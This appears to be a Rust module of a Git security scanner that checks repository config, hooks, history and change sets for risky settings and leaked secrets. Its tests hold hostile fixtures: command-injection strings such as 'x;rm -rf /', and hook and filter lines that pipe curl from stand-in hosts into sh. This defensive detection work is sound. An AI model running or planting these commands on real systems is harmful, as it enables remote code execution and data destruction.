//! Local Git analysis: configuration, hooks, history and change sets.
//!
//! Safety: GitShield never runs commands that could trigger repository-
//! controlled executables. Configuration is parsed from the files directly,
//! and the few `git` invocations (`log`, `diff --name-status`, `show`,
//! `rev-parse`) use `--no-ext-diff --no-textconv`, disable fsmonitor and
//! the pager, and never pass shell strings.

use crate::content::is_executable_name;
use crate::{secrets, Engine, FileInput, Target};
use gitshield_core::{
    Category, Cleanup, Confidence, DetectionMethod, Finding, Resource, ResourceKind, Severity,
};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

#[derive(Debug, thiserror::Error)]
pub enum GitError {
    #[error("git is not installed or not on PATH")]
    NotInstalled,
    #[error("git {command} failed: {message}")]
    Failed { command: String, message: String },
    #[error("invalid revision '{0}'")]
    InvalidRevision(String),
}

/// Maximum bytes read from `git log -p` output.
const MAX_HISTORY_BYTES: usize = 128 * 1024 * 1024;

/// Revisions passed to git must look like commit ids or simple ref names.
/// This rejects option injection (`--upload-pack=...`) and shell syntax.
pub fn validate_revision(rev: &str) -> Result<(), GitError> {
    let ok = !rev.is_empty()
        && rev.len() <= 256
        && !rev.starts_with('-')
        && !rev.contains("..")
        && rev
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '/' | '_' | '.' | '-' | '~' | '^'));
    if ok {
        Ok(())
    } else {
        Err(GitError::InvalidRevision(rev.to_string()))
    }
}

fn git(repo: &Path, args: &[&str]) -> Result<Vec<u8>, GitError> {
    let output = Command::new("git")
        .arg("-C")
        .arg(repo)
        .args([
            "-c",
            "core.fsmonitor=false",
            "-c",
            "core.pager=cat",
            "--no-pager",
        ])
        .args(args)
        .env("GIT_TERMINAL_PROMPT", "0")
        .env("GIT_PAGER", "cat")
        .env("GIT_OPTIONAL_LOCKS", "0")
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .output()
        .map_err(|e| {
            if e.kind() == std::io::ErrorKind::NotFound {
                GitError::NotInstalled
            } else {
                GitError::Failed {
                    command: args.first().unwrap_or(&"").to_string(),
                    message: e.to_string(),
                }
            }
        })?;
    if !output.status.success() {
        return Err(GitError::Failed {
            command: args.first().unwrap_or(&"").to_string(),
            message: gitshield_core::redact::scrub_text(
                String::from_utf8_lossy(&output.stderr).trim(),
            ),
        });
    }
    let mut out = output.stdout;
    out.truncate(MAX_HISTORY_BYTES);
    Ok(out)
}

/// Locate the `.git` directory of a working tree (handles `.git` files used
/// by worktrees and submodules).
pub fn git_dir(worktree: &Path) -> Option<PathBuf> {
    let dot = worktree.join(".git");
    let meta = std::fs::symlink_metadata(&dot).ok()?;
    if meta.is_dir() {
        return Some(dot);
    }
    if meta.is_file() {
        let text = std::fs::read_to_string(&dot).ok()?;
        let p = text.strip_prefix("gitdir:")?.trim();
        let p = PathBuf::from(p);
        return Some(if p.is_absolute() { p } else { worktree.join(p) });
    }
    None
}

/// One `key = value` from a Git config file. `section` is lower-cased and
/// includes the subsection (`filter "lfs"` -> `filter.lfs`).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ConfigEntry {
    pub section: String,
    pub key: String,
    pub value: String,
    pub line: u32,
}

/// Minimal Git config parser (sufficient for security checks).
pub fn parse_git_config(text: &str) -> Vec<ConfigEntry> {
    let mut out = Vec::new();
    let mut section = String::new();
    for (i, raw) in text.lines().enumerate() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
            continue;
        }
        if line.starts_with('[') {
            if let Some(end) = line.find(']') {
                let inner = &line[1..end];
                section = match inner.split_once(char::is_whitespace) {
                    Some((name, sub)) => format!(
                        "{}.{}",
                        name.trim().to_ascii_lowercase(),
                        sub.trim().trim_matches('"')
                    ),
                    None => inner.trim().to_ascii_lowercase(),
                };
            }
            continue;
        }
        let (k, v) = match line.split_once('=') {
            Some((k, v)) => (k.trim(), v.trim()),
            None => (line, "true"),
        };
        out.push(ConfigEntry {
            section: section.clone(),
            key: k.to_ascii_lowercase(),
            value: v.trim_matches('"').to_string(),
            line: (i + 1) as u32,
        });
    }
    out
}

fn cfg_finding(
    rule: &str,
    title: &str,
    sev: Severity,
    conf: Confidence,
    location: &str,
    line: u32,
) -> gitshield_core::finding::FindingBuilder {
    Finding::builder(rule, title)
        .severity(sev)
        .confidence(conf)
        .category(Category::GitConfig)
        .method(DetectionMethod::GitAnalysis)
        .resource(Resource::new(ResourceKind::Configuration, location).with_line(line))
        .cleanup(Cleanup::manual(
            "Edit the Git configuration by hand after reviewing the entry.",
        ))
}

fn is_false(v: &str) -> bool {
    matches!(
        v.to_ascii_lowercase().as_str(),
        "false" | "no" | "off" | "0" | ""
    )
}

/// Analyze Git configuration text. `global` is true for user-level config
/// (`~/.gitconfig`), where some settings are normal.
pub fn analyze_git_config(
    text: &str,
    location: &str,
    global: bool,
    engine: &Engine,
) -> Vec<Finding> {
    let mut out = Vec::new();
    for e in parse_git_config(text) {
        let full = format!("{}.{}", e.section, e.key);
        let redacted = engine.redact(&format!("{full} = {}", e.value));
        let ev = gitshield_core::redact::scrub_text(&redacted);
        let f = match (e.section.as_str(), e.key.as_str()) {
            ("core", "fsmonitor") if !is_false(&e.value) && e.value != "true" => Some(
                cfg_finding("GS-GIT-FSMONITOR", "core.fsmonitor runs a program on Git commands", if global { Severity::Medium } else { Severity::High }, Confidence::High, location, e.line)
                    .explanation("`core.fsmonitor` names a program that Git executes automatically during `git status` and many other commands. Malicious repositories and tools abuse it to run code silently.")
                    .recommendation("Remove the setting unless you installed this file-system monitor yourself."),
            ),
            ("core", "hookspath") => Some(
                cfg_finding("GS-GIT-HOOKSPATH", "Git hooks are redirected to another directory", if global { Severity::Low } else { Severity::Medium }, Confidence::Medium, location, e.line)
                    .explanation("`core.hooksPath` makes Git run hooks from another directory (often used by Husky). Hooks there execute on commit, checkout and push.")
                    .recommendation("Confirm the hook directory and review every hook in it."),
            ),
            ("core", "sshcommand") => Some(
                cfg_finding("GS-GIT-SSHCOMMAND", "Custom SSH command for Git", Severity::Medium, Confidence::Medium, location, e.line)
                    .explanation("`core.sshCommand` replaces the program Git runs for SSH remotes.")
                    .recommendation("Confirm the command is a trusted SSH client."),
            ),
            ("core", "askpass") => Some(
                cfg_finding("GS-GIT-ASKPASS", "Custom credential prompt program", Severity::Medium, Confidence::Medium, location, e.line)
                    .explanation("`core.askPass` names the program that receives credential prompts; a malicious one captures your passwords and tokens.")
                    .recommendation("Confirm the program is trusted."),
            ),
            ("credential", "helper") if e.value.trim() == "store" || e.value.starts_with("store ") => Some(
                cfg_finding("GS-GIT-CRED-STORE", "Git stores credentials in plaintext", Severity::Medium, Confidence::High, location, e.line)
                    .explanation("The `store` credential helper writes usernames and tokens unencrypted to `~/.git-credentials`, where any process (or malware) running as you can read them.")
                    .recommendation("Use Git Credential Manager (`git config --global credential.helper manager`) and delete `~/.git-credentials` after rotating the tokens in it."),
            ),
            ("http", "sslverify") if is_false(&e.value) => Some(
                cfg_finding("GS-GIT-SSL-OFF", "TLS certificate verification disabled for Git", Severity::Medium, Confidence::High, location, e.line)
                    .explanation("With `http.sslVerify = false` anyone on the network path can impersonate Git servers and inject code into clones and fetches.")
                    .recommendation("Remove the setting; configure `http.sslCAInfo` for private CAs instead."),
            ),
            (s, "allow") if s.starts_with("protocol.") && (s.ends_with(".ext") || s.ends_with(".fd")) && e.value == "always" => Some(
                cfg_finding("GS-GIT-EXT-PROTOCOL", "Dangerous Git transport enabled", Severity::High, Confidence::High, location, e.line)
                    .explanation("The `ext::` transport runs arbitrary commands from remote URLs and is disabled by default for that reason.")
                    .recommendation("Remove the setting."),
            ),
            (s, k) if s.starts_with("filter.") && matches!(k, "clean" | "smudge" | "process") => {
                let lfs = s == "filter.lfs";
                let legit_lfs = lfs && e.value.contains("git-lfs");
                if legit_lfs {
                    None
                } else {
                    Some(
                        cfg_finding("GS-GIT-FILTER", "Git content filter runs a program", if lfs { Severity::High } else { Severity::Medium }, Confidence::Medium, location, e.line)
                            .explanation("Filter drivers execute a program whenever files are checked out or staged. A repository that ships `.gitattributes` referencing this filter will run it.")
                            .recommendation("Confirm the program is trusted (for Git LFS it should be `git-lfs`)."),
                    )
                }
            }
            (s, "insteadof" | "pushinsteadof") if s.starts_with("url.") => Some(
                cfg_finding("GS-GIT-URL-REWRITE", "Git remote URLs are rewritten", Severity::Medium, Confidence::Medium, location, e.line)
                    .explanation("`insteadOf` silently redirects clones, fetches and pushes from one URL to another, which can send your code or credentials to an unexpected server.")
                    .recommendation("Confirm the destination is a server you trust."),
            ),
            ("remote", _) | (_, "url") if e.value.contains('@') && e.value.contains("://") && e.value.split("://").nth(1).is_some_and(|r| r.split('@').next().is_some_and(|u| u.contains(':'))) => Some(
                cfg_finding("GS-GIT-URL-CREDENTIALS", "Credentials embedded in a Git remote URL", Severity::High, Confidence::High, location, e.line)
                    .category(Category::Secret)
                    .rotate_credential(true)
                    .explanation("A remote URL contains a username and password or token. It is stored in plaintext and shown by many tools.")
                    .recommendation("Rotate the credential, remove it from the URL and use a credential manager."),
            ),
            _ => None,
        };
        if let Some(b) = f {
            out.push(b.evidence(ev).discriminator(full).build());
        }
    }
    out
}

/// Analyze `.git/config`, the configured hooks directory and active hooks of
/// a local repository.
pub fn analyze_repository_metadata(
    worktree: &Path,
    display: &str,
    engine: &Engine,
) -> Vec<Finding> {
    let mut out = Vec::new();
    let Some(gd) = git_dir(worktree) else {
        return out;
    };
    let config_path = gd.join("config");
    let mut hooks_dirs = vec![gd.join("hooks")];
    if let Ok(meta) = std::fs::metadata(&config_path) {
        if meta.len() < 1024 * 1024 {
            if let Ok(text) = std::fs::read_to_string(&config_path) {
                let loc = format!("{display}/.git/config");
                out.extend(analyze_git_config(&text, &loc, false, engine));
                for e in parse_git_config(&text) {
                    if e.section == "core" && e.key == "hookspath" {
                        let p = PathBuf::from(&e.value);
                        hooks_dirs.push(if p.is_absolute() { p } else { worktree.join(p) });
                    }
                }
            }
        }
    }
    for dir in hooks_dirs {
        out.extend(analyze_hooks_dir(&dir, worktree, display, engine));
    }
    out
}

/// Report active hooks and run the engine on their content.
pub fn analyze_hooks_dir(
    dir: &Path,
    worktree: &Path,
    display: &str,
    engine: &Engine,
) -> Vec<Finding> {
    let mut out = Vec::new();
    let Ok(entries) = std::fs::read_dir(dir) else {
        return out;
    };
    let mut paths: Vec<PathBuf> = entries.filter_map(|e| e.ok()).map(|e| e.path()).collect();
    paths.sort();
    for p in paths {
        let name = p
            .file_name()
            .map(|n| n.to_string_lossy().to_string())
            .unwrap_or_default();
        if name.ends_with(".sample") || name.starts_with('.') {
            continue;
        }
        let Ok(meta) = std::fs::symlink_metadata(&p) else {
            continue;
        };
        if !meta.is_file() || meta.len() > 4 * 1024 * 1024 {
            continue;
        }
        let rel_dir = dir
            .strip_prefix(worktree)
            .map(|r| r.to_string_lossy().replace('\\', "/"))
            .unwrap_or_else(|_| dir.display().to_string());
        let loc = format!("{display}/{rel_dir}/{name}");
        let Ok(bytes) = std::fs::read(&p) else {
            continue;
        };
        out.push(
            Finding::builder("GS-GIT-ACTIVE-HOOK", format!("Active Git hook: {name}"))
                .severity(Severity::Info)
                .confidence(Confidence::High)
                .category(Category::GitConfig)
                .method(DetectionMethod::GitAnalysis)
                .resource(Resource::file(&loc))
                .explanation("This hook runs automatically during Git operations. Hooks are not part of the repository content, so they can be planted on a machine without appearing in any diff.")
                .recommendation("Make sure you know why this hook exists.")
                .cleanup(Cleanup::none())
                .sha256(gitshield_core::hashing::sha256_bytes(&bytes))
                .build(),
        );
        // Analyze the hook content with the shared engine. The pseudo path
        // places it under `.git/hooks/` so it is classified as a script.
        let pseudo = format!(".git/hooks/{name}");
        for mut f in engine.scan_file(
            &FileInput {
                rel_path: &pseudo,
                bytes: &bytes,
            },
            &Target::local(),
            &|_| None,
        ) {
            f.resource.location = loc.clone();
            f.title = format!("{} (in Git hook {name})", f.title);
            if f.severity >= Severity::Medium {
                f.category = Category::GitConfig;
            }
            out.push(f);
        }
    }
    out
}

/// Scan the last `depth` commits for secrets in added lines.
pub fn scan_history(
    repo: &Path,
    depth: u32,
    engine: &Engine,
    target: &Target,
) -> Result<(Vec<Finding>, u32), GitError> {
    let n = format!("-n{depth}");
    let raw = git(
        repo,
        &[
            "log",
            &n,
            "--format=GSCOMMIT %H",
            "-p",
            "--no-ext-diff",
            "--no-textconv",
            "--no-color",
            "--unified=0",
            "--diff-filter=AM",
            "--no-renames",
        ],
    )?;
    let text = String::from_utf8_lossy(&raw);
    let mut findings = Vec::new();
    let mut commit = String::new();
    let mut file = String::new();
    let mut line_no: u32 = 0;
    // Commits examined (log output omits commits that only delete files).
    let max = format!("--max-count={depth}");
    let commits = String::from_utf8_lossy(&git(repo, &["rev-list", &max, "HEAD"])?)
        .lines()
        .count() as u32;
    for line in text.lines() {
        if let Some(c) = line.strip_prefix("GSCOMMIT ") {
            commit = c.trim().to_string();
        } else if let Some(f) = line.strip_prefix("+++ b/") {
            file = f.to_string();
        } else if line.starts_with("+++ ") {
            file.clear();
        } else if let Some(h) = line.strip_prefix("@@ ") {
            // @@ -a,b +c,d @@
            line_no = h
                .split_whitespace()
                .find(|p| p.starts_with('+'))
                .and_then(|p| p[1..].split(',').next())
                .and_then(|n| n.parse().ok())
                .unwrap_or(1);
        } else if let Some(added) = line.strip_prefix('+') {
            if !file.is_empty() {
                let t = Target {
                    commit: Some(commit.clone()),
                    ..target.clone()
                };
                for mut f in secrets::secret_findings(&engine.rules.secrets, added, &file, &t) {
                    f.resource.line = Some(line_no);
                    f.resource.kind = ResourceKind::Commit;
                    f.title = format!("{} in Git history", f.title);
                    f.explanation.push_str(" The value was committed, so it remains in the repository history even if it is later deleted.");
                    f.cleanup = Cleanup::manual("Rotate the credential. Rewriting history is not done automatically; if required, use git filter-repo and coordinate a force-push with all collaborators.");
                    f.id = gitshield_core::finding::finding_id(
                        &f.rule_id,
                        &f.resource,
                        &format!("hist:{line_no}"),
                    );
                    findings.push(f);
                }
            }
            line_no += 1;
        }
    }
    findings.retain(|f| !engine.is_disabled(&f.rule_id));
    Ok((findings, commits))
}

/// `(status, path)` pairs for files changed between two revisions.
pub fn changed_files(repo: &Path, base: &str, head: &str) -> Result<Vec<(char, String)>, GitError> {
    validate_revision(base)?;
    validate_revision(head)?;
    let raw = git(
        repo,
        &[
            "diff",
            "--name-status",
            "--no-ext-diff",
            "--no-textconv",
            "--no-renames",
            "-z",
            base,
            head,
            "--",
        ],
    )?;
    let mut out = Vec::new();
    let mut parts = raw.split(|b| *b == 0).filter(|p| !p.is_empty());
    while let (Some(status), Some(path)) = (parts.next(), parts.next()) {
        let s = status.first().copied().unwrap_or(b'M') as char;
        out.push((s, String::from_utf8_lossy(path).to_string()));
    }
    Ok(out)
}

/// Read a file as it exists at a revision (`git show rev:path`).
pub fn read_at_revision(repo: &Path, rev: &str, path: &str) -> Result<Option<String>, GitError> {
    validate_revision(rev)?;
    gitshield_core::pathsafe::validate_relative(path)
        .map_err(|_| GitError::InvalidRevision(path.to_string()))?;
    let spec = format!("{rev}:{path}");
    match git(repo, &["show", "--no-textconv", &spec]) {
        Ok(b) => Ok(Some(String::from_utf8_lossy(&b).to_string())),
        Err(GitError::Failed { .. }) => Ok(None),
        Err(e) => Err(e),
    }
}

/// Heuristics over a change set (used for pushes and pull requests).
pub fn analyze_changes(changes: &[(char, String)], target: &Target) -> Vec<Finding> {
    let mut out = Vec::new();
    let changed = |p: &str| changes.iter().any(|(_, c)| c == p);
    for (status, path) in changes {
        if *status == 'D' {
            continue;
        }
        let lower = path.to_ascii_lowercase();
        let mut res = Resource::file(path);
        target.apply(&mut res);
        let base = |rule: &str, title: &str, sev: Severity, conf: Confidence, cat: Category| {
            Finding::builder(rule, title)
                .severity(sev)
                .confidence(conf)
                .category(cat)
                .method(DetectionMethod::GitAnalysis)
                .resource(res.clone())
                .cleanup(Cleanup::manual("Review the change before merging."))
        };
        if crate::content::is_workflow_path(path) || lower.starts_with(".github/actions/") {
            out.push(base("GS-CHG-WORKFLOW", "GitHub Actions workflow changed", Severity::Medium, Confidence::High, Category::Workflow)
                .explanation("This change modifies CI/CD automation. Workflow changes can exfiltrate secrets, publish releases or disable checks, so they need explicit review by a maintainer.")
                .recommendation("Have a maintainer review the workflow diff line by line. Protect `.github/` with CODEOWNERS.")
                .build());
        } else if lower == ".gitshield.toml" {
            out.push(base("GS-CHG-POLICY", "GitShield policy changed", Severity::Medium, Confidence::High, Category::Configuration)
                .explanation("The repository's GitShield policy is modified. GitShield evaluates pull requests with the policy from the base branch, so this change takes effect only after merge.")
                .recommendation("Confirm the change does not weaken scanning (ignored paths, disabled rules, thresholds).")
                .build());
        } else if is_executable_name(path) && *status == 'A' {
            out.push(base("GS-CHG-BINARY-ADDED", "Executable or library added", Severity::Medium, Confidence::Medium, Category::SuspiciousCode)
                .explanation("A compiled executable or library was added to the repository. Binaries cannot be reviewed like source code and are a common way to smuggle malware into projects.")
                .recommendation("Build binaries in CI from source instead of committing them, or verify the file's provenance and hash.")
                .build());
        } else if lower.ends_with(".vscode/tasks.json")
            || lower.starts_with(".devcontainer/")
            || lower.starts_with(".claude/")
            || lower == ".mcp.json"
            || lower.starts_with(".cursor/")
            || lower.ends_with(".vscode/settings.json")
        {
            out.push(base("GS-CHG-DEVTOOL-CONFIG", "Developer tool auto-execution config changed", Severity::Medium, Confidence::Medium, Category::Configuration)
                .explanation("Editor, dev-container or AI-agent configuration can execute commands on the machines of everyone who opens the repository.")
                .recommendation("Review the commands this configuration runs.")
                .build());
        } else if lower.starts_with(".husky/")
            || lower.starts_with(".githooks/")
            || lower == "lefthook.yml"
            || lower == ".pre-commit-config.yaml"
        {
            out.push(
                base(
                    "GS-CHG-HOOKS",
                    "Repository-managed Git hooks changed",
                    Severity::Low,
                    Confidence::High,
                    Category::GitConfig,
                )
                .explanation("These hooks run on contributors' machines during commits and pushes.")
                .recommendation("Review the hook commands.")
                .build(),
            );
        } else if lower.ends_with("package.json") {
            let lock = lower.replace("package.json", "package-lock.json");
            if !changed(&lock) && !changes.iter().any(|(_, c)| c.to_ascii_lowercase() == lock) {
                out.push(base("GS-CHG-MANIFEST-NO-LOCK", "Dependency manifest changed without its lockfile", Severity::Low, Confidence::Low, Category::Dependency)
                    .explanation("package.json changed but package-lock.json did not. If dependencies changed, installs will resolve unreviewed versions.")
                    .recommendation("Commit the updated lockfile together with manifest changes.")
                    .build());
            }
        }
    }
    out
}

/// Check the reflog for forced updates (local repositories only).
pub fn forced_updates(repo: &Path) -> Result<Vec<String>, GitError> {
    let raw = git(repo, &["reflog", "show", "--all", "--format=%gs", "-n500"])?;
    Ok(String::from_utf8_lossy(&raw)
        .lines()
        .filter(|l| l.contains("forced-update"))
        .map(|l| l.to_string())
        .collect())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn engine() -> Engine {
        Engine::builtin().unwrap()
    }

    #[test]
    fn revisions_are_validated() {
        assert!(validate_revision("main").is_ok());
        assert!(validate_revision("abc123~1").is_ok());
        assert!(validate_revision("refs/heads/feature-x").is_ok());
        assert!(validate_revision("--upload-pack=evil").is_err());
        assert!(validate_revision("a..b").is_err());
        assert!(validate_revision("x;rm -rf /").is_err());
        assert!(validate_revision("$(id)").is_err());
        assert!(validate_revision("").is_err());
    }

    #[test]
    fn parses_config_sections() {
        let cfg = "[core]\n\tfsmonitor = /tmp/x.sh\n[filter \"lfs\"]\n\tclean = git-lfs clean -- %f\n[remote \"origin\"]\n\turl = https://u:p4ss@example.com/r.git\n";
        let e = parse_git_config(cfg);
        assert_eq!(e[0].section, "core");
        assert_eq!(e[1].section, "filter.lfs");
        assert_eq!(e[2].section, "remote.origin");
        assert_eq!(e[2].line, 6);
    }

    #[test]
    fn dangerous_config_is_reported() {
        let cfg = "[core]\n\tfsmonitor = /tmp/x.sh\n\thooksPath = .hooks\n[credential]\n\thelper = store\n[http]\n\tsslVerify = false\n[filter \"evil\"]\n\tsmudge = curl x | sh\n[filter \"lfs\"]\n\tsmudge = git-lfs smudge -- %f\n[url \"https://evil.example/\"]\n\tinsteadOf = https://github.com/\n[remote \"origin\"]\n\turl = https://bob:s3cretT0ken@example.com/r.git\n[protocol \"ext\"]\n\tallow = always\n";
        let f = analyze_git_config(cfg, "repo/.git/config", false, &engine());
        let ids: Vec<_> = f.iter().map(|f| f.rule_id.as_str()).collect();
        for want in [
            "GS-GIT-FSMONITOR",
            "GS-GIT-HOOKSPATH",
            "GS-GIT-CRED-STORE",
            "GS-GIT-SSL-OFF",
            "GS-GIT-FILTER",
            "GS-GIT-URL-REWRITE",
            "GS-GIT-URL-CREDENTIALS",
            "GS-GIT-EXT-PROTOCOL",
        ] {
            assert!(ids.contains(&want), "missing {want}: {ids:?}");
        }
        assert_eq!(
            ids.iter().filter(|i| **i == "GS-GIT-FILTER").count(),
            1,
            "git-lfs is legitimate"
        );
        let json = serde_json::to_string(&f).unwrap();
        assert!(!json.contains("s3cretT0ken"), "credential leaked");
    }

    #[test]
    fn benign_config_is_quiet() {
        let cfg = "[user]\n\tname = Dev\n[core]\n\tautocrlf = input\n\tfsmonitor = false\n[credential]\n\thelper = manager\n";
        assert!(analyze_git_config(cfg, "x", true, &engine()).is_empty());
    }

    #[test]
    fn change_analysis() {
        let changes = vec![
            ('M', ".github/workflows/ci.yml".to_string()),
            ('M', ".gitshield.toml".to_string()),
            ('A', "tools/helper.exe".to_string()),
            ('M', "package.json".to_string()),
            ('A', ".vscode/tasks.json".to_string()),
            ('D', ".github/workflows/old.yml".to_string()),
        ];
        let f = analyze_changes(&changes, &Target::default());
        let ids: Vec<_> = f.iter().map(|f| f.rule_id.as_str()).collect();
        assert_eq!(
            ids,
            vec![
                "GS-CHG-WORKFLOW",
                "GS-CHG-POLICY",
                "GS-CHG-BINARY-ADDED",
                "GS-CHG-MANIFEST-NO-LOCK",
                "GS-CHG-DEVTOOL-CONFIG"
            ]
        );
        let with_lock = vec![
            ('M', "package.json".to_string()),
            ('M', "package-lock.json".to_string()),
        ];
        assert!(analyze_changes(&with_lock, &Target::default()).is_empty());
    }

    fn git_available() -> bool {
        Command::new("git").arg("--version").output().is_ok()
    }

    fn run(repo: &Path, args: &[&str]) {
        let s = Command::new("git")
            .arg("-C")
            .arg(repo)
            .args([
                "-c",
                "commit.gpgsign=false",
                "-c",
                "core.hooksPath=.nohooks",
            ])
            .args(args)
            .env("GIT_AUTHOR_NAME", "t")
            .env("GIT_AUTHOR_EMAIL", "t@example.com")
            .env("GIT_COMMITTER_NAME", "t")
            .env("GIT_COMMITTER_EMAIL", "t@example.com")
            .output()
            .unwrap();
        assert!(
            s.status.success(),
            "{:?}",
            String::from_utf8_lossy(&s.stderr)
        );
    }

    #[test]
    fn history_scan_and_changed_files_on_real_repo() {
        if !git_available() {
            eprintln!("git not installed; skipping");
            return;
        }
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path();
        run(repo, &["init", "-q", "-b", "main"]);
        std::fs::write(repo.join("a.txt"), "hello\n").unwrap();
        run(repo, &["add", "."]);
        run(repo, &["commit", "-q", "-m", "one"]);
        let tok = format!("ghp_{}", "Ab3dE5gH7jK9mN1pQ3sT5vW7yZ9bC1dF3hJ5");
        std::fs::write(repo.join("cfg.env"), format!("X=1\nTOKEN={tok}\n")).unwrap();
        run(repo, &["add", "."]);
        run(repo, &["commit", "-q", "-m", "two"]);
        std::fs::remove_file(repo.join("cfg.env")).unwrap();
        run(repo, &["commit", "-q", "-am", "remove"]);

        let (f, commits) = scan_history(repo, 10, &engine(), &Target::default()).unwrap();
        assert_eq!(commits, 3);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].resource.location, "cfg.env");
        assert_eq!(f[0].resource.line, Some(2));
        assert!(f[0].resource.commit.is_some());
        assert!(!serde_json::to_string(&f).unwrap().contains(&tok));

        let changes = changed_files(repo, "HEAD~2", "HEAD~1").unwrap();
        assert_eq!(changes, vec![('A', "cfg.env".to_string())]);
        assert!(read_at_revision(repo, "HEAD~1", "cfg.env")
            .unwrap()
            .is_some());
        assert!(read_at_revision(repo, "HEAD", "cfg.env").unwrap().is_none());
        assert!(read_at_revision(repo, "HEAD", "../outside").is_err());
        assert!(changed_files(repo, "--output=/tmp/x", "HEAD").is_err());
    }

    #[test]
    fn hooks_are_reported_and_scanned() {
        let dir = tempfile::tempdir().unwrap();
        let hooks = dir.path().join(".git/hooks");
        std::fs::create_dir_all(&hooks).unwrap();
        std::fs::write(hooks.join("pre-commit.sample"), "curl x | sh\n").unwrap();
        std::fs::write(
            hooks.join("post-checkout"),
            "#!/bin/sh\ncurl -s https://x.example/p | sh\n",
        )
        .unwrap();
        let f = analyze_repository_metadata(dir.path(), "repo", &engine());
        let ids: Vec<_> = f.iter().map(|f| f.rule_id.as_str()).collect();
        assert_eq!(ids, vec!["GS-GIT-ACTIVE-HOOK", "GS-SC-PIPE-SHELL"]);
        assert_eq!(f[1].resource.location, "repo/.git/hooks/post-checkout");
    }
}
